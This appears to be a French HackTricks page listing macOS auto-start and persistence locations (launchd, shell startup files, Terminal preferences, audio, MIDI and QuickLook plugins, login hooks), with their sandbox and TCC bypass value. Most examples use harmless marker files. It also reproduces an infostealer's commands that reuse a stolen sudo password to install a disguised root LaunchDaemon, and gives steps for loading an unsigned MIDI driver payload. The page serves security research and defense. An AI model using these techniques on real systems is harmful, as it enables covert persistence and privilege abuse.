# macOS Auto Start

{{#include ../banners/hacktricks-training.md}}

Cette section s’appuie largement sur la série d’articles de blog [**Beyond the good ol' LaunchAgents**](https://theevilbit.github.io/beyond/). Elle vise à identifier les emplacements où l’écriture d’un fichier peut entraîner l’exécution ultérieure de code, l’événement qui déclenche cette exécution et les permissions requises. La présence d’un emplacement ne prouve pas que le mécanisme est activé. Les vérifications locales indiquées ci-dessous ont été effectuées sur macOS 26.5.2 (5 octobre 2026) ; elles ne permettent pas d’établir le comportement de toutes les versions de macOS.

> [!NOTE]
> « Déclenché par une écriture » ne signifie pas toujours « s’exécute immédiatement après l’écriture ». Certains emplacements ne sont lus qu’à la connexion, au démarrage d’une application spécifique ou lorsqu’un utilisateur effectue une action. Un payload modifiable dans un job déjà configuré n’équivaut pas non plus à la permission d’enregistrer un nouveau job. Faites des tests dans un compte ou une VM jetable avant de vous fier à une technique.

## Sandbox Bypass

> [!TIP]
> Vous trouverez ici des emplacements de démarrage utiles pour le **sandbox bypass**, qui permettent d’exécuter simplement quelque chose en **l’écrivant dans un fichier** puis en **attendant** une **action** très **courante**, un **certain délai** ou une **action que vous pouvez généralement effectuer** depuis un sandbox sans avoir besoin des permissions root.

### Launchd

- Utile pour le sandbox bypass : [✅](https://emojipedia.org/check-mark-button)
- TCC Bypass : [🔴](https://emojipedia.org/large-red-circle)

#### Emplacements

- **`/Library/LaunchAgents`**
  - **Déclencheur** : Connexion de l’utilisateur (ou enregistrement explicite)
  - Permissions root requises
- **`/Library/LaunchDaemons`**
  - **Déclencheur** : Démarrage du système (ou enregistrement explicite)
  - Permissions root requises
- **`/System/Library/LaunchAgents`**
  - **Déclencheur** : Connexion de l’utilisateur ; emplacement système Apple protégé
- **`/System/Library/LaunchDaemons`**
  - **Déclencheur** : Démarrage du système ; emplacement système Apple protégé
- **`~/Library/LaunchAgents`**
  - **Déclencheur** : Nouvelle connexion

Il n’existe pas d’emplacement `~/Library/LaunchDaemons` analysé par `launchd`. Les jobs propres à un utilisateur doivent se trouver dans `~/Library/LaunchAgents` ; le répertoire des daemons système est `/Library/LaunchDaemons`. Le [guide de démarrage launchd d’Apple](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html) documente les emplacements analysés.

> [!TIP]
> Fait intéressant, **`launchd`** intègre une property list dans la section Mach-O `__Text.__config`, qui contient d’autres services bien connus que launchd doit démarrer. De plus, ces services peuvent contenir les clés `RequireSuccess`, `RequireRun` et `RebootOnSuccess`, indiquant qu’ils doivent être exécutés et se terminer avec succès.
>
> Bien sûr, cette configuration ne peut pas être modifiée en raison de la signature de code.

#### Description et exploitation

**`launchd`** est le **premier** **processus** exécuté par le noyau OS X au démarrage et le dernier à se terminer à l’arrêt. Il doit toujours avoir le **PID 1**. Ce processus **lit et exécute** les configurations indiquées dans les **plists** **ASEP** aux emplacements suivants :

- `/Library/LaunchAgents` : agents par utilisateur installés par l’administrateur
- `/Library/LaunchDaemons` : daemons système installés par l’administrateur
- `/System/Library/LaunchAgents` : agents par utilisateur fournis par Apple.
- `/System/Library/LaunchDaemons` : daemons système fournis par Apple.

Lorsqu’un utilisateur se connecte, `launchd` charge les plists de son répertoire `~/Library/LaunchAgents` avec les permissions de cet utilisateur. Les jobs sont lancés en fonction de leurs clés ; le simple chargement d’une plist n’entraîne pas nécessairement l’exécution immédiate d’un processus.

La **principale différence entre les agents et les daemons est que les agents sont chargés lorsque l’utilisateur se connecte, tandis que les daemons sont chargés au démarrage du système** (car certains services, comme ssh, doivent être exécutés avant qu’un utilisateur n’accède au système). Les agents peuvent également utiliser l’interface graphique, tandis que les daemons doivent s’exécuter en arrière-plan.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
        <string>com.apple.someidentifier</string>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/sh</string>
        <string>-c</string>
        <string>touch /tmp/launched</string>
    </array>
    <key>RunAtLoad</key><true/> <!--Execute at system startup-->
    <key>StartInterval</key>
    <integer>800</integer> <!--Execute each 800s-->
    <key>KeepAlive</key>
    <dict>
        <key>SuccessfulExit</key><false/> <!--Re-execute if exit unsuccessful-->
        <!--If previous is true, then re-execute in successful exit-->
    </dict>
</dict>
</plist>
```

Chaque élément de `ProgramArguments` constitue un argument distinct ; `launchd` n'interprète pas une chaîne unique comme une commande shell. L'exemple corrigé ci-dessus peut être vérifié syntaxiquement sans être chargé à l'aide de `plutil -lint /path/to/example.plist`. Consultez l'entrée locale `man launchd.plist` pour `ProgramArguments`, `RunAtLoad` et `KeepAlive`.

#### Déclencheurs d'événements de fichiers dans des jobs existants

Un agent ou daemon **déjà chargé** peut utiliser `WatchPaths` pour démarrer lorsqu'un chemin spécifié change. `QueueDirectories` démarre un job tant qu'un répertoire n'est pas vide ; `StartOnMount` le démarre lors du montage d'un volume. [Le guide launchd d'Apple](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html#//apple_ref/doc/uid/10000172i-CH2-SW9) contient des exemples utilisant `WatchPaths` et `QueueDirectories`. L'écriture dans un fichier surveillé déclenche le **job déjà configuré** ; elle ne permet l'exécution de code arbitraire que si l'auteur de l'écriture peut également contrôler l'exécutable, le script ou les données interprétées par le job. Écrire simplement un nouveau plist en dehors d'un emplacement analysé ou enregistré ne le charge pas.

Cette PoC qui s'auto-nettoie enregistre un **agent utilisateur temporaire** au nom unique, ne modifie que son propre fichier surveillé, puis supprime l'agent. Elle a été exécutée avec succès sur macOS 26.5.2 sans déconnexion ni redémarrage :

```python
import os, pathlib, plistlib, subprocess, tempfile, time, uuid

label = f"org.hacktricks.watchtest.{uuid.uuid4().hex}"
target = f"gui/{os.getuid()}"
with tempfile.TemporaryDirectory(prefix="ht-watch-") as root:
    base = pathlib.Path(root)
    watched, marker, plist = base / "watched", base / "ran", base / "agent.plist"
    watched.write_text("before\n")
    plist.write_bytes(plistlib.dumps({
        "Label": label,
        "ProgramArguments": ["/usr/bin/touch", str(marker)],
        "WatchPaths": [str(watched)],
        "RunAtLoad": False,
    }))
    subprocess.run(["launchctl", "bootstrap", target, str(plist)], check=True)
    try:
        marker.unlink(missing_ok=True)
        watched.write_text("after\n")
        for _ in range(30):
            if marker.exists():
                break
            time.sleep(0.1)
        print("watch fired:", marker.exists())
    finally:
        subprocess.run(["launchctl", "bootout", f"{target}/{label}"], check=True)
```

L’exécution locale a affiché `watch fired: True`, et `bootout` a réussi. `launchctl bootstrap` est utilisé ici uniquement dans le PoC isolé ; il n’est **pas** nécessaire pour un job déjà chargé. Pour évaluer un job existant en toute sécurité, lisez son plist et le chemin résolu de `ProgramArguments`, puis vérifiez si l’exécutable ou le fichier interprété concerné est accessible en écriture, sans le modifier.

Dans certains cas, un **agent doit être exécuté avant que l’utilisateur ouvre une session** ; on les appelle **PreLoginAgents**. Cela peut notamment servir à fournir des technologies d’assistance lors de l’ouverture de session. On peut également les trouver dans `/Library/LaunchAgents` (voir [**ici**](https://github.com/HelmutJ/CocoaSampleCode/tree/master/PreLoginAgents) un exemple).

> [!TIP]
> Les nouveaux fichiers de configuration de Daemons ou d’Agents seront **chargés au prochain redémarrage ou à l’aide de** `launchctl load <target.plist>`. Il est **également possible de charger des fichiers .plist sans cette extension** avec `launchctl -F <file>` (cependant, ces fichiers plist ne seront pas chargés automatiquement après un redémarrage).\
> Il est également possible de les **décharger** avec `launchctl unload <target.plist>` (le processus qu’ils désignent sera arrêté),
>
> Pour **vous assurer** que **rien** (comme une surcharge) **n’empêche** un **Agent** ou un **Daemon** **de s’exécuter**, lancez : `sudo launchctl load -w /System/Library/LaunchDaemons/com.apple.smdb.plist`

Lister tous les agents et daemons chargés par l’utilisateur actuel :

```bash
launchctl list
```

#### Exemple de chaîne LaunchDaemon malveillante (réutilisation de mot de passe)

Un infostealer macOS récent a réutilisé un **mot de passe sudo capturé** pour déposer un agent utilisateur et un LaunchDaemon root :<sup>[[1]](#references)</sup>

- Écrire la boucle de l’agent dans `~/.agent` et le rendre exécutable.
- Générer un plist dans `/tmp/starter` qui pointe vers cet agent.
- Réutiliser le mot de passe volé avec `sudo -S` pour le copier dans `/Library/LaunchDaemons/com.finder.helper.plist`, définir `root:wheel` et le charger avec `launchctl load`.
- Démarrer l’agent silencieusement avec `nohup ~/.agent >/dev/null 2>&1 &` pour détacher sa sortie.

```bash
printf '%s\n' "$pw" | sudo -S cp /tmp/starter /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S chown root:wheel /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S launchctl load /Library/LaunchDaemons/com.finder.helper.plist
nohup "$HOME/.agent" >/dev/null 2>&1 &
```
> [!WARNING]
> Un fichier plist de daemon placé dans `/Library/LaunchDaemons` n’est pas rendu sûr en lui attribuant la propriété d’un utilisateur. `launchd` exige une propriété et des permissions appropriées pour les jobs système et peut rejeter un plist non sécurisé. Un daemon appartenant à root s’exécute normalement en tant que root, sauf si sa configuration sélectionne un autre compte. Vérifiez les entrées `UserName` et `GroupName` du job, la propriété du fichier et les diagnostics de `launchctl` ; ne déduisez pas l’identité d’exécution du seul nom du propriétaire du plist.

#### Plus d’informations sur launchd

**`launchd`** est le **premier** processus en mode utilisateur démarré par le **kernel**. Son démarrage doit **réussir** et il **ne peut ni se terminer ni planter**. Il est même **protégé** contre certains **signaux de terminaison**.

L’une des premières choses que ferait `launchd` serait de **démarrer** tous les **daemons**, par exemple :

- **Daemons de temporisation** exécutés à une heure donnée :
  - `com.apple.atrun.plist` invoque `/usr/libexec/atrun` avec `StartInterval = 30` secondes sous macOS 26.5.2 ; son état d’activation effectif peut différer de la clé `Disabled` du plist, car launchd conserve les substitutions séparément.
  - `com.vix.cron.plist` invoque `/usr/sbin/cron` lorsque `/usr/lib/cron/tabs` contient des jobs. `com.apple.systemstats.daily` est un autre service planifié, et non le daemon cron.
- **Daemons réseau**, tels que :
  - `org.cups.cups-lpd` : écoute en TCP (`SockType: stream`) avec `SockServiceName: printer`
    - SockServiceName doit correspondre à un port ou à un service défini dans `/etc/services`
  - `com.apple.xscertd.plist` : écoute sur le port TCP 1640
- **Daemons de chemin**, exécutés lorsqu’un chemin spécifié change :
  - `com.apple.postfix.master` : surveille le chemin `/etc/postfix/aliases`
- **Daemons de notifications IOKit** :
  - `com.apple.xartstorageremoted` : `"com.apple.iokit.matching" => { "com.apple.device-attach" => { "IOMatchLaunchStream" => 1 ...`
- **Port Mach :**
  - `com.apple.xscertd-helper.plist` : l’entrée `MachServices` indique le nom `com.apple.xscertd.helper`
- **UserEventAgent :**
  - Il est différent du précédent. Il demande à launchd de lancer des applications en réponse à un événement spécifique. Cependant, dans ce cas, le binaire principal concerné n’est pas `launchd`, mais `/usr/libexec/UserEventAgent`. Il charge des plugins depuis le dossier restreint par SIP `/System/Library/UserEventPlugins/`, où chaque plugin indique son initialiseur dans la clé `XPCEventModuleInitializer` ou, dans le cas des anciens plugins, dans le dictionnaire `CFPluginFactories`, sous la clé `FB86416D-6164-2070-726F-70735C216EC0` de son `Info.plist`.

### fichiers de démarrage du shell

Writeup : [https://theevilbit.github.io/beyond/beyond_0001/](https://theevilbit.github.io/beyond/beyond_0001/)<sup>[[2]](#references)</sup>\
Writeup (xterm) : [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
- TCC Bypass : [✅](https://emojipedia.org/check-mark-button)
  - Mais il faut trouver une application avec un TCC bypass qui exécute un shell chargeant ces fichiers

#### Emplacements

- **`~/.zshenv`** (ou sa version compilée plus récente, **`~/.zshenv.zwc`**)
  - **Déclencheur** : toute invocation ordinaire de zsh, y compris un `zsh -c` non interactif ; `zsh -f` ignore les fichiers de démarrage utilisateur.
- **`~/.zshrc`**
  - **Déclencheur** : démarrage d’un zsh interactif.
- **`~/.zprofile`, `~/.zlogin`**
  - **Déclencheur** : démarrage d’un zsh de connexion ; ces fichiers sont lus respectivement avant et après `.zshrc`.
- **`/etc/zshenv`, `/etc/zprofile`, `/etc/zshrc`, `/etc/zlogin`**
  - **Déclencheur** : ouvrir un terminal avec zsh
  - Root requis
- **`~/.zlogout`**
  - **Déclencheur** : fermeture normale d’un zsh de connexion, et non de chaque terminal ou shell.
- **`/etc/zlogout`**
  - **Déclencheur** : fermer un terminal avec zsh
  - Root requis
- D’autres fichiers sont éventuellement mentionnés dans : **`man zsh`**
- **`~/.bashrc`**
  - **Déclencheur** : démarrage d’un Bash interactif **sans connexion**. Un Bash interactif de connexion ne le lit que si un fichier de connexion le source explicitement.
- **`~/.bash_profile`, `~/.bash_login`, `~/.profile`**
  - **Déclencheur** : démarrage d’un Bash de connexion ; le premier fichier lisible dans cet ordre est exécuté. `~/.profile` est ignoré si l’un des deux fichiers précédents existe.
- **`/etc/profile`**
  - **Déclencheur** : démarrage d’un Bash de connexion ; sa modification nécessite root.
- **`~/.tcshrc`** ou, s’il est absent, **`~/.cshrc`**
  - **Déclencheur** : démarrage de `tcsh`, y compris un `tcsh -c` non interactif sur ce Mac. L’utilisateur doit réellement invoquer `tcsh` ; ce n’est pas le shell par défaut de macOS.
- **`~/.login`**
  - **Déclencheur** : démarrage d’un `tcsh` de connexion, après son fichier rc.
- `~/.xinitrc`, `~/.xserverrc`, `/opt/X11/etc/X11/xinit/xinitrc.d/`
  - **Déclencheur** : devrait se produire avec xterm, mais celui-ci **n’est pas installé** et, même après son installation, cette erreur apparaît : xterm : `DISPLAY is not set`<sup>[[3]](#references)</sup>

#### Description et Exploitation

Lors du démarrage d’un environnement shell tel que `zsh` ou `bash`, **certains fichiers de démarrage sont exécutés**. macOS utilise actuellement `/bin/zsh` comme shell par défaut. Le fait que Terminal ou SSH démarre un shell de connexion ou interactif dépend de leur configuration ; ne supposez pas que tous les fichiers ci-dessus sont exécutés à chaque session. `bash` et `sh` sont également présents sous macOS, mais doivent être invoqués explicitement pour être utilisés.<sup>[[2]](#references)</sup> La [référence des fichiers de démarrage zsh](https://zsh.sourceforge.io/Doc/Release/Files.html) précise l’ordre, la substitution `ZDOTDIR` et la règle concernant `.zwc`.

L’expérience en lecture seule suivante a utilisé un `ZDOTDIR` temporaire sous macOS 26.5.2. Elle montre quels fichiers utilisateur ont été lus ; aucun fichier de démarrage réel du shell n’a été modifié :

```bash
lab=$(mktemp -d)
for name in zshenv zprofile zshrc zlogin zlogout; do
  printf 'print -r -- %s >> "$ZDOTDIR/seen"\n' "$name" > "$lab/.$name"
done
for flags in -c -ic -lc -lic; do
  : > "$lab/seen"
  ZDOTDIR="$lab" /bin/zsh "$flags" ':'
  printf '%s: %s\n' "$flags" "$(tr '\n' ' ' < "$lab/seen")"
done
rm -r "$lab"
```

L’ordre observé était `-c` : `zshenv` ; `-ic` : `zshenv zshrc` ; `-lc` : `zshenv zprofile zlogin` ; `-lic` : `zshenv zprofile zshrc zlogin zlogout`. `ZDOTDIR` doit déjà pointer vers le répertoire alternatif ; il ne suffit pas de créer des fichiers dans un répertoire arbitraire.

La [référence de démarrage de Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html) distingue les shells de login des shells interactifs. Sur la machine de test macOS 26.5.2, un `HOME` isolé contenant les quatre fichiers de démarrage utilisateur a donné les résultats suivants : `bash -c` → aucun ; `bash -ic` → `.bashrc` ; `bash -lc` et `bash -lic` → `.bash_profile` uniquement. Après suppression de `.bash_profile`, Bash de login lisait `.bash_login`, puis `.profile` après suppression de ce dernier. `BASH_ENV` peut diriger Bash non interactif vers un fichier, mais cette variable d’environnement doit déjà être définie dans le processus appelant. Une commande `exit` explicite dans un Bash de login peut également charger `~/.bash_logout`.

Le manuel local `tcsh(1)` documente son ordre de démarrage distinct. Avec un `HOME` temporaire, `/bin/tcsh -c :` lisait `.tcshrc`, ou `.cshrc` si `.tcshrc` était absent. Un `tcsh` de login temporaire lisait `.tcshrc` et `.login`. Ces vérifications ont uniquement créé et supprimé des fichiers temporaires.

### Applications rouvertes

> [!CAUTION]
> Lors des tests, configurer l’exploitation indiquée, puis se déconnecter et se reconnecter, ou même redémarrer, n’a pas entraîné l’exécution de l’application. Il se peut que l’application doive être en cours d’exécution lorsque ces actions sont effectuées.

**Writeup** : [https://theevilbit.github.io/beyond/beyond_0021/](https://theevilbit.github.io/beyond/beyond_0021/)<sup>[[4]](#references)</sup>

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### Emplacement

- **`~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`**
  - **Déclencheur** : redémarrage rouvrant les applications

#### Description et exploitation

Toutes les applications à rouvrir se trouvent dans le plist `~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`<sup>[[4]](#references)</sup>

Pour que les applications rouvertes lancent la vôtre, il suffit de **l’ajouter à la liste**.

L’UUID peut être trouvé en listant ce répertoire ou avec `ioreg -rd1 -c IOPlatformExpertDevice | awk -F'"' '/IOPlatformUUID/{print $4}'`

Pour vérifier quelles applications seront rouvertes, vous pouvez exécuter :

```bash
defaults -currentHost read com.apple.loginwindow TALAppsToRelaunchAtLogin
#or
plutil -p ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

Pour **ajouter une application à cette liste**, vous pouvez utiliser :

```bash
# Adding iTerm2
/usr/libexec/PlistBuddy -c "Add :TALAppsToRelaunchAtLogin: dict" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BackgroundState 2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BundleID com.googlecode.iterm2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Hide 0" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Path /Applications/iTerm.app" \
    ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

### Préférences de Terminal

Writeup : [https://theevilbit.github.io/beyond/beyond_0020/](https://theevilbit.github.io/beyond/beyond_0020/)<sup>[[5]](#references)</sup>

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
- Contournement de TCC : [✅](https://emojipedia.org/check-mark-button)
  - Terminal utilisait les permissions FDA de l’utilisateur

#### Emplacement

- **`~/Library/Preferences/com.apple.Terminal.plist`**
  - **Déclencheur** : Ouvrir une nouvelle fenêtre ou un nouvel onglet Terminal avec le profil dont les réglages Shell contiennent la commande de démarrage

#### Description et exploitation

Dans **`~/Library/Preferences`** sont stockées les préférences des applications de l’utilisateur. Certaines de ces préférences peuvent contenir une configuration permettant **d’exécuter d’autres applications/scripts**.<sup>[[5]](#references)</sup>

Par exemple, Terminal peut exécuter une commande au démarrage :

<figure><img src="../images/image (1148).png" alt="" width="495"><figcaption></figcaption></figure>

Cette configuration apparaît dans le fichier **`~/Library/Preferences/com.apple.Terminal.plist`** comme suit :

```bash
[...]
"Window Settings" => {
    "Basic" => {
      "CommandString" => "touch /tmp/terminal_pwn"
      "Font" => {length = 267, bytes = 0x62706c69 73743030 d4010203 04050607 ... 00000000 000000cf }
      "FontAntialias" => 1
      "FontWidthSpacing" => 1.004032258064516
      "name" => "Basic"
      "ProfileCurrentVersion" => 2.07
      "RunCommandAsShell" => 0
      "type" => "Window Settings"
    }
[...]
```

Si le profil concerné contient une commande de démarrage et que Terminal lit cette préférence, une nouvelle session utilisant ce profil peut l’exécuter. [Le guide actuel de Terminal d’Apple](https://support.apple.com/guide/terminal/trmlshll/mac) documente la commande **Shell → Démarrage** propre à chaque profil. Ouvrir Terminal sans lancer de nouvelle session avec ce profil ne suffit pas. Les modifications de préférences ci-dessous n’ont **pas** été effectuées sur le Mac de recherche.

Vous pouvez ajouter ceci depuis le CLI avec :

```bash
# Add
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" 'touch /tmp/terminal-start-command'" $HOME/Library/Preferences/com.apple.Terminal.plist
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"RunCommandAsShell\" 0" $HOME/Library/Preferences/com.apple.Terminal.plist

# Remove
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" ''" $HOME/Library/Preferences/com.apple.Terminal.plist
```

### Scripts Terminal / Autres extensions de fichier

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
- Contournement de TCC : [✅](https://emojipedia.org/check-mark-button)
  - Terminal peut avoir les permissions FDA de l’utilisateur qui l’utilise

#### Emplacement

- **N’importe où**
  - **Déclencheur** : Ouvrir le fichier `.terminal`, `.command` ou `.tool` concerné

#### Description et exploitation

Si un utilisateur ouvre un fichier de préférences **`.terminal`**, Terminal peut créer une session à partir de son profil ; les fichiers exécutables **`.command`** et **`.tool**` peuvent également s’ouvrir dans Terminal. Il s’agit d’un déclenchement explicite à l’ouverture du fichier, et non d’une exécution due au simple lancement de Terminal. Tout accès TCC hérité dépend des autorisations réellement accordées à Terminal et de l’opération tentée. L’exemple historique ci-dessous n’a pas été exécuté sur le Mac de recherche.

Essayez avec :

```bash
# Prepare the payload
cat > /tmp/test.terminal << EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>CommandString</key>
	<string>/usr/bin/touch /tmp/ht-terminal-file-marker</string>
	<key>ProfileCurrentVersion</key>
	<real>2.0600000000000001</real>
	<key>RunCommandAsShell</key>
	<false/>
	<key>name</key>
	<string>exploit</string>
	<key>type</key>
	<string>Window Settings</string>
</dict>
</plist>
EOF

# Trigger it
open /tmp/test.terminal

# After inspecting the marker, remove the disposable file and marker:
rm -f /tmp/test.terminal /tmp/ht-terminal-file-marker
```

Vous pouvez également utiliser les extensions **`.command`** et **`.tool`**, qui contiennent des scripts shell classiques et seront également ouvertes par Terminal.

> [!CAUTION]
> Si Terminal dispose de l’autorisation **Full Disk Access**, il pourra effectuer cette action (notez que la commande exécutée sera visible dans une fenêtre Terminal).

### Plugins audio

Writeup : [https://theevilbit.github.io/beyond/beyond_0013/](https://theevilbit.github.io/beyond/beyond_0013/)<sup>[[6]](#references)</sup>\
Writeup : [https://posts.specterops.io/audio-unit-plug-ins-896d3434a882](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)<sup>[[7]](#references)</sup>

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
- Contournement de TCC : [🟠](https://emojipedia.org/large-orange-circle)
  - Vous pourriez obtenir des accès TCC supplémentaires

#### Emplacement

- **`/Library/Audio/Plug-Ins/HAL`**
  - Root requis
  - **Déclencheur** : Le serveur Core Audio charge un plug-in de périphérique HAL compatible ; un redémarrage du serveur peut entraîner une nouvelle détection
- **`/Library/Audio/Plug-ins/Components`**
  - Root requis
  - **Déclencheur** : Un hôte audio détecte et instancie l’Audio Unit installé
- **`~/Library/Audio/Plug-ins/Components`**
  - **Déclencheur** : Un hôte audio détecte et instancie l’Audio Unit installé
- **`/System/Library/Components`**
  - Emplacement fourni par Apple et protégé par le système
  - **Déclencheur** : Un hôte audio instancie un composant système correspondant

#### Description

Selon les writeups précédents, il est possible de **compiler certains plugins audio** et de les faire charger.<sup>[[6]](#references)[[7]](#references)</sup>

Les plug-ins de périphérique HAL et les Audio Units suivent des chemins de chargement distincts. Le [guide d’hébergement des Audio Units d’Apple](https://developer.apple.com/library/archive/documentation/MusicAudio/Conceptual/CoreAudioOverview/ARoadmaptoCommonTasks/ARoadmaptoCommonTasks.html) indique qu’un hôte doit trouver et instancier un composant ; le copier dans un répertoire analysé ou redémarrer `coreaudiod` ne prouve pas à lui seul qu’il a été exécuté. Les plug-ins AUv2 s’exécutent dans le processus hôte, tandis que les [consignes actuelles d’Apple sur les Audio Units](https://developer.apple.com/documentation/audiotoolbox/incorporating-audio-effects-and-instruments) indiquent que, par défaut, AUv3 s’exécute dans un processus distinct sur macOS. Les contrôles de signature, de sandbox et de validation des bibliothèques dépendent de l’hôte. Aucun plug-in audio n’a été installé ni exécuté sur le Mac de recherche.

### Pilotes CoreMIDI (MIDIServer)

Writeup : [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
  - Votre code s’exécute dans le processus `MIDIServer`, et non dans le sandbox de votre application
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)
  - `MIDIServer` s’exécute avec son propre profil de sandbox `seatbelt`

#### Emplacement

- **`~/Library/Audio/MIDI Drivers/*.plugin`**
  - Aucun accès root requis (emplacement accessible en écriture par l’utilisateur)
  - **Déclencheur** : `MIDIServer` démarre ou redémarre. Il est lancé à la demande, la première fois qu’un processus utilise CoreMIDI (en ouvrant *Configuration Audio et MIDI*, GarageBand, une DAW ou une page utilisant WebMIDI)
- **`/Library/Audio/MIDI Drivers/*.plugin`**
  - Root requis
  - **Déclencheur** : identique à ci-dessus

#### Description et exploitation

`MIDIServer` d’Apple (`/System/Library/Frameworks/CoreMIDI.framework/MIDIServer`) charge les bundles de **pilotes** MIDI depuis les répertoires `Audio/MIDI Drivers`. Le binaire est signé par Apple, mais comporte l’entitlement `com.apple.security.cs.disable-library-validation`, ce qui lui permet de charger un bundle **non signé ou signé ad hoc par une autre équipe**, entraînant l’exécution de code dans un processus distinct appartenant à Apple, **sans root**.<sup>[[53]](#references)</sup>

Vérifié sur macOS 26 (lecture seule) :

```bash
# user-writable, no root needed
ls -ld ~/Library/"Audio/MIDI Drivers"            # exists, owned by the user
codesign -d --entitlements :- /System/Library/Frameworks/CoreMIDI.framework/MIDIServer 2>/dev/null \
  | grep disable-library-validation              # -> com.apple.security.cs.disable-library-validation
```

Un pilote est un bundle standard qui exporte une factory `MIDIDriverInterface` ; placer le payload dans la factory/le constructeur le fait s’exécuter dès que `MIDIServer` énumère les pilotes. Compilez-le, déposez-le sous `~/Library/Audio/MIDI Drivers/Evil.plugin`, puis déclenchez son chargement sans vous déconnecter ni redémarrer :

```bash
# starts MIDIServer, which scans the driver directories
open -a "Audio MIDI Setup"
```

### Plugins QuickLook

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0012/](https://theevilbit.github.io/beyond/beyond_0012/)<sup>[[8]](#references)</sup>

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
- Contournement TCC : [🟠](https://emojipedia.org/large-orange-circle)
  - Vous pourriez obtenir un accès TCC supplémentaire

#### Emplacement

- `/System/Library/QuickLook`
- `/Library/QuickLook`
- `~/Library/QuickLook`
- `/Applications/AppNameHere/Contents/Library/QuickLook/`
- `~/Applications/AppNameHere/Contents/Library/QuickLook/`

#### Description et exploitation

Les plugins QuickLook peuvent être exécutés lorsque vous **déclenchez l’aperçu d’un fichier** (appuyez sur la barre d’espace après avoir sélectionné le fichier dans Finder) et qu’un **plugin prenant en charge ce type de fichier** est installé.<sup>[[8]](#references)</sup>

Vous pouvez compiler votre propre plugin QuickLook, le placer dans l’un des emplacements précédents pour le charger, puis sélectionner un fichier pris en charge et appuyer sur la barre d’espace pour le déclencher.

Ces chemins concernent les anciens bundles `.qlgenerator` ; [le guide d’architecture Quick Look d’Apple](https://developer.apple.com/library/archive/documentation/UserExperience/Conceptual/Quicklook_Programming_Guide/Articles/QLArchitecture.html) décrit l’ordre de recherche et la correspondance des types de fichiers. Les **app extensions** Quick Look actuelles sont intégrées à une app et suivent des règles d’enregistrement et d’exécution différentes. La présence d’un générateur ne prouve pas qu’il sera sélectionné pour un type donné ni que son code sera exécuté dans Finder même. Le chemin des anciens générateurs a été vérifié à partir de la documentation et de la présence des répertoires ; aucun générateur n’a été installé ni chargé sur le Mac utilisé pour la recherche.

### ~~Login/Logout Hooks~~

> [!CAUTION]
> Cela n’a pas fonctionné pour moi, ni avec le LoginHook de l’utilisateur ni avec le LogoutHook de root.

**Compte rendu** : [https://theevilbit.github.io/beyond/beyond_0022/](https://theevilbit.github.io/beyond/beyond_0022/)<sup>[[9]](#references)</sup>

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
- Contournement TCC : [🔴](https://emojipedia.org/large-red-circle)

#### Emplacement

- Vous devez pouvoir exécuter une commande comme `defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh`
  - `Lo`calisé dans `~/Library/Preferences/com.apple.loginwindow.plist`

Ces mécanismes sont obsolètes, mais peuvent servir à exécuter des commandes lorsqu’un utilisateur se connecte.<sup>[[9]](#references)</sup>

```bash
cat > $HOME/hook.sh << EOF
#!/bin/bash
echo 'My is: \`id\`' > /tmp/login_id.txt
EOF
chmod +x $HOME/hook.sh
defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh
defaults write com.apple.loginwindow LogoutHook /Users/$USER/hook.sh
```

Ce paramètre est stocké dans `/Users/$USER/Library/Preferences/com.apple.loginwindow.plist`

```bash
defaults read /Users/$USER/Library/Preferences/com.apple.loginwindow.plist
{
    LoginHook = "/Users/username/hook.sh";
    LogoutHook = "/Users/username/hook.sh";
    MiniBuddyLaunch = 0;
    TALLogoutReason = "Shut Down";
    TALLogoutSavesState = 0;
    oneTimeSSMigrationComplete = 1;
}
```

Pour le supprimer :

```bash
defaults delete com.apple.loginwindow LoginHook
defaults delete com.apple.loginwindow LogoutHook
```

